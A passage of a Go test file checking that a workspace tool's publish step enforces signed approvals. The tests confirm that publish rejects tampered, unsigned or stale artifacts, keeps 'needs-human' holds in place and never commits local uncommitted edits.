	after, _ := os.ReadFile(yamlPath)
	if strings.Contains(string(after), "status: shipped") {
		t.Fatalf("publish overwrote a human's needs-human:\n%s", after)
	}

	// 2. a human edited the acceptance commands after the evaluation
	changed := strings.Replace(string(orig), "run: test -f VERSION", "run: test -f OTHER", 1)
	if changed == string(orig) {
		t.Fatal("test setup: nothing to change")
	}
	must(t, os.WriteFile(yamlPath, []byte(changed), 0o644))
	e.commitMeta("a human changed the acceptance commands")
	contains(t, e.wsFail("publish", exp), "cambió desde que se evaluó")

	// 3. neither verdicts nor evidence from the artifact are written over a decided initiative
	must(t, os.WriteFile(yamlPath, []byte(moved), 0o644))
	planted := filepath.Join(exp, id, "initiative", "evidence", "planted.txt")
	must(t, os.MkdirAll(filepath.Dir(planted), 0o755))
	must(t, os.WriteFile(planted, []byte("x"), 0o644))
	_, _ = e.ws("", "publish", exp)
	if _, err := os.Stat(filepath.Join(e.dir, "initiatives", id, "evidence", "planted.txt")); err == nil {
		t.Fatal("evidence from the artifact was written over a needs-human initiative")
	}
}

// reopenInitiative simulates a retry of an approval whose first publication did not finish:
// the committed initiative is back in-progress (a shipped one is refused on purpose).
func reopenInitiative(t *testing.T, e *env, id string) {
	t.Helper()
	p := filepath.Join(e.dir, "initiatives", id, "initiative.yaml")
	raw, err := os.ReadFile(p)
	must(t, err)
	must(t, os.WriteFile(p, []byte(regexp.MustCompile(`(?m)^status:.*$`).ReplaceAllString(string(raw), "status: in-progress")), 0o644))
	e.commitMeta("reopen " + id)
}

// resignApproval recomputes the record digest of an exported approval and signs it with key,
// as an evaluate job that holds the key could.
func resignApproval(t *testing.T, exp, id, key string) {
	t.Helper()
	recDir := filepath.Join(exp, id, "initiative")
	var files []string
	filepath.WalkDir(recDir, func(p string, d os.DirEntry, err error) error {
		if err == nil && d.Type().IsRegular() {
			rel, _ := filepath.Rel(recDir, p)
			files = append(files, filepath.ToSlash(rel))
		}
		return nil
	})
	sort.Strings(files)
	h := sha256.New()
	for _, f := range files {
		b, _ := os.ReadFile(filepath.Join(recDir, filepath.FromSlash(f)))
		fmt.Fprintf(h, "%s\x00%d\x00", f, len(b))
		h.Write(b)
	}
	apPath := filepath.Join(exp, id, "approval.json")
	var ap map[string]any
	b, _ := os.ReadFile(apPath)
	must(t, json.Unmarshal(b, &ap))
	ap["record"] = hex.EncodeToString(h.Sum(nil))
	nb, _ := json.MarshalIndent(ap, "", "  ")
	must(t, os.WriteFile(apPath, nb, 0o644))
	mac := hmac.New(sha256.New, []byte(key))
	mac.Write(nb)
	must(t, os.WriteFile(filepath.Join(exp, id, "approval.sig"), []byte(hex.EncodeToString(mac.Sum(nil))), 0o644))
}

// A signed evaluate job that reports needs-human stops the publication; it does not ship over it.
func TestSignedNeedsHumanFromEvaluateIsNotPublished(t *testing.T) {
	const key = "k-nh"
	t.Setenv("WS_APPROVAL_KEY", key)
	e, id := crossEnv(t)
	e.commitMeta("committed")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	yp := filepath.Join(exp, id, "initiative", "initiative.yaml")
	raw, err := os.ReadFile(yp)
	must(t, err)
	must(t, os.WriteFile(yp, []byte(regexp.MustCompile(`(?m)^status:.*$`).ReplaceAllString(string(raw), "status: needs-human")), 0o644))
	resignApproval(t, exp, id, key)
	contains(t, e.wsFail("publish", exp), "needs-human")
	after, _ := os.ReadFile(filepath.Join(e.dir, "initiatives", id, "initiative.yaml"))
	if strings.Contains(string(after), "status: shipped") || strings.Contains(ghLog(e), "pr create") {
		t.Fatalf("a needs-human evaluation was published:\n%s\n%s", after, ghLog(e))
	}
}

// An uncommitted edit to a spec is never committed by publish, and an artifact with one bad
// approval imports none of its records.
func TestPublishDoesNotCommitLocalSpecEditsNorImportOnAuthFailure(t *testing.T) {
	const key = "k-wip"
	t.Setenv("WS_APPROVAL_KEY", key)
	e, id := crossEnv(t)
	e.commitMeta("committed")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	head := e.git(e.dir, "rev-parse", "HEAD")
	reqPath := filepath.Join(e.dir, "initiatives", id, "requirement.md")
	orig, _ := os.ReadFile(reqPath)
	must(t, os.WriteFile(reqPath, append(orig, []byte("\nwip edit\n")...), 0o644))
	_, _ = e.ws("", "publish", exp)
	if e.git(e.dir, "rev-parse", "HEAD") != head {
		t.Fatalf("publish committed an uncommitted spec edit:\n%s", e.git(e.dir, "log", "--stat", "-3"))
	}
	// tampered approval.json: nothing is imported from the artifact
	must(t, os.WriteFile(reqPath, orig, 0o644))
	ap := filepath.Join(exp, id, "approval.json")
	b, _ := os.ReadFile(ap)
	must(t, os.WriteFile(ap, []byte(strings.Replace(string(b), id, id+"x", 1)), 0o644))
	_, out := e.ws("", "publish", exp)
	contains(t, out, "no se pudieron autenticar")
	if e.git(e.dir, "rev-parse", "HEAD") != head {
		t.Fatal("an artifact with a failed approval left a commit in the meta-repo")
	}
}

// The whole artifact is authenticated before any record is imported: a tampered signed
// per-approval record or an unreadable approval stops the import of the signed _initiatives
// records too, and the meta-repo HEAD does not move.
func TestAnyUnauthenticatedApprovalBlocksTheRecordImport(t *testing.T) {
	cases := map[string]func(t *testing.T, exp, id string){
		"record digest": func(t *testing.T, exp, id string) {
			must(t, os.WriteFile(filepath.Join(exp, id, "initiative", "extra.txt"), []byte("x"), 0o644))
		},
		"unreadable approval": func(t *testing.T, exp, id string) {
			ap := filepath.Join(exp, id, "approval.json")
			must(t, os.Remove(ap))
			must(t, os.Mkdir(ap, 0o755)) // exists but cannot be read as a file
		},
		"malformed approval": func(t *testing.T, exp, id string) {
			must(t, os.WriteFile(filepath.Join(exp, id, "approval.json"), []byte("{"), 0o644))
		},
	}
	for name, tamper := range cases {
		t.Run(name, func(t *testing.T) {
			t.Setenv("WS_APPROVAL_KEY", "k-whole")
			e, id := crossEnv(t)
			e.commitMeta("committed")
			exp := filepath.Join(e.root, "approved")
			e.wsOK("ship", id, "--export", exp)
			m, err := manifest.Load(e.dir)
			must(t, err)
			ev := filepath.Join(e.dir, "initiatives", id, "evidence")
			must(t, os.MkdirAll(ev, 0o755))
			must(t, os.WriteFile(filepath.Join(ev, "planted.txt"), []byte("p"), 0o644))
			must(t, gate.ExportRecords(m, exp)) // signed records carrying planted evidence
			must(t, os.Remove(filepath.Join(ev, "planted.txt")))
			head := e.git(e.dir, "rev-parse", "HEAD")
			tamper(t, exp, id)
			_, out := e.ws("", "publish", exp)
			contains(t, out, "no se pudieron autenticar")
			if e.git(e.dir, "rev-parse", "HEAD") != head {
				t.Fatalf("an artifact with an unauthenticated approval moved the meta-repo:\n%s", e.git(e.dir, "log", "--stat", "-2"))
			}
			if _, err := os.Stat(filepath.Join(ev, "planted.txt")); err == nil {
				t.Fatal("records were imported from an artifact that failed authentication")
			}
			if strings.Contains(ghLog(e), "pr create") {
				t.Fatalf("published from a tampered approval:\n%s", ghLog(e))
			}
		})
	}
}

// A local, uncommitted edit inside the initiative directory is never swept into the import
// commit: the record is not applied over a dirty directory.
func TestImportDoesNotCommitLocalEditsInTheInitiativeDir(t *testing.T) {
	t.Setenv("WS_APPROVAL_KEY", "k-dirty")
	e, id := crossEnv(t)
	e.commitMeta("committed")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	m, err := manifest.Load(e.dir)
	must(t, err)
	must(t, gate.ExportRecords(m, exp))
	wip := filepath.Join(e.dir, "initiatives", id, "evidence", "local-wip.txt")
	must(t, os.MkdirAll(filepath.Dir(wip), 0o755))
	must(t, os.WriteFile(wip, []byte("mine"), 0o644))
	_, _ = e.ws("", "publish", exp)
	if out := e.git(e.dir, "log", "--all", "--name-only", "--format="); strings.Contains(out, "local-wip.txt") {
		t.Fatalf("a local edit was committed by publish:\n%s", out)
	}
}

// A refused publication (uncommitted spec or dirty directory) never commits that directory on
// its way back to in-progress.
func TestRefusedPublishDoesNotCommitLocalEditsWhenReopening(t *testing.T) {
	t.Setenv("WS_APPROVAL_KEY", "k-reopen")
	e, id := crossEnv(t)
	e.commitMeta("committed")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	yp := filepath.Join(e.dir, "initiatives", id, "initiative.yaml")
	raw, _ := os.ReadFile(yp)
	must(t, os.WriteFile(yp, []byte(regexp.MustCompile(`(?m)^status:.*$`).ReplaceAllString(string(raw), "status: approved")), 0o644))
	e.commitMeta("approved")
	head := e.git(e.dir, "rev-parse", "HEAD")
	must(t, os.MkdirAll(filepath.Join(e.dir, "initiatives", id, "evidence"), 0o755))
	must(t, os.WriteFile(filepath.Join(e.dir, "initiatives", id, "evidence", "local-wip.txt"), []byte("mine"), 0o644))
	rq := filepath.Join(e.dir, "initiatives", id, "requirement.md")
	rb, _ := os.ReadFile(rq)
	must(t, os.WriteFile(rq, append(rb, []byte("\ninjected\n")...), 0o644))
	_, _ = e.ws("", "publish", exp)
	if e.git(e.dir, "rev-parse", "HEAD") != head {
		t.Fatalf("a refused publish committed local edits:\n%s", e.git(e.dir, "log", "--stat", "-2"))
	}
}

// An unsigned artifact whose own record says needs-human is not published.
func TestUnsignedNeedsHumanRecordIsNotPublished(t *testing.T) {
	e, id := crossEnv(t) // WS_ALLOW_UNSIGNED=1, no key
	e.commitMeta("committed")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	yp := filepath.Join(exp, id, "initiative", "initiative.yaml")
	raw, _ := os.ReadFile(yp)
	must(t, os.WriteFile(yp, []byte(regexp.MustCompile(`(?m)^status:.*$`).ReplaceAllString(string(raw), "status: needs-human")), 0o644))
	contains(t, e.wsFail("publish", exp), "needs-human")
	if strings.Contains(ghLog(e), "pr create") {
		t.Fatalf("published an unsigned needs-human evaluation:\n%s", ghLog(e))
	}
}

// Any spec field changed after the evaluation (here the title; projects, auto... alike) makes
// the approval stale.
func TestPublishRefusesAnySpecFieldChangedAfterEvaluate(t *testing.T) {
	t.Setenv("WS_APPROVAL_KEY", "k-spec")
	e, id := crossEnv(t)
	e.commitMeta("committed")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	yp := filepath.Join(e.dir, "initiatives", id, "initiative.yaml")
	raw, _ := os.ReadFile(yp)
	changed := regexp.MustCompile(`(?m)^title:.*$`).ReplaceAllString(string(raw), "title: Otro alcance")
	if changed == string(raw) {
		t.Fatal("test setup: no title line")
	}
	must(t, os.WriteFile(yp, []byte(changed), 0o644))
	e.commitMeta("a human changed the spec")
	contains(t, e.wsFail("publish", exp), "cambió desde que se evaluó")
	if strings.Contains(ghLog(e), "pr create") {
		t.Fatalf("a stale approval was published:\n%s", ghLog(e))
	}
}

// A re-evaluation after a failed publication rebuilds ws/<id> from the base: its approved SHA
// does not descend from what the earlier attempt pushed, and publish still replaces it.
func TestPublishReplacesTheBranchLeftByAnEarlierAttempt(t *testing.T) {
	e, id := crossEnv(t)
	e.commitMeta("committed")
	exp := filepath.Join(e.root, "approved")
	e.wsOK("ship", id, "--export", exp)
	libRemote := filepath.Join(e.remote, "lib.git")
	other := filepath.Join(e.root, "earlier")
	e.git(e.root, "clone", "-q", libRemote, other)
	must(t, os.WriteFile(filepath.Join(other, "EARLIER"), []byte("x"), 0o644))
	e.git(other, "add", "-A")
	e.git(other, "commit", "-qm", "an earlier attempt")
	e.git(other, "push", "-q", "origin", "HEAD:refs/heads/ws/"+id)
	e.wsOK("publish", exp)
	var ap gate.Approval
	raw, _ := os.ReadFile(filepath.Join(exp, id, "approval.json"))
	must(t, json.Unmarshal(raw, &ap))
	for _, a := range ap.Targets {
		if a.Name == "lib" {
			if got := e.git(libRemote, "rev-parse", "refs/heads/ws/"+id); got != a.SHA {
				t.Fatalf("ws/%s should be the approved %s, got %s", id, a.SHA, got)
			}
		}
	}
}
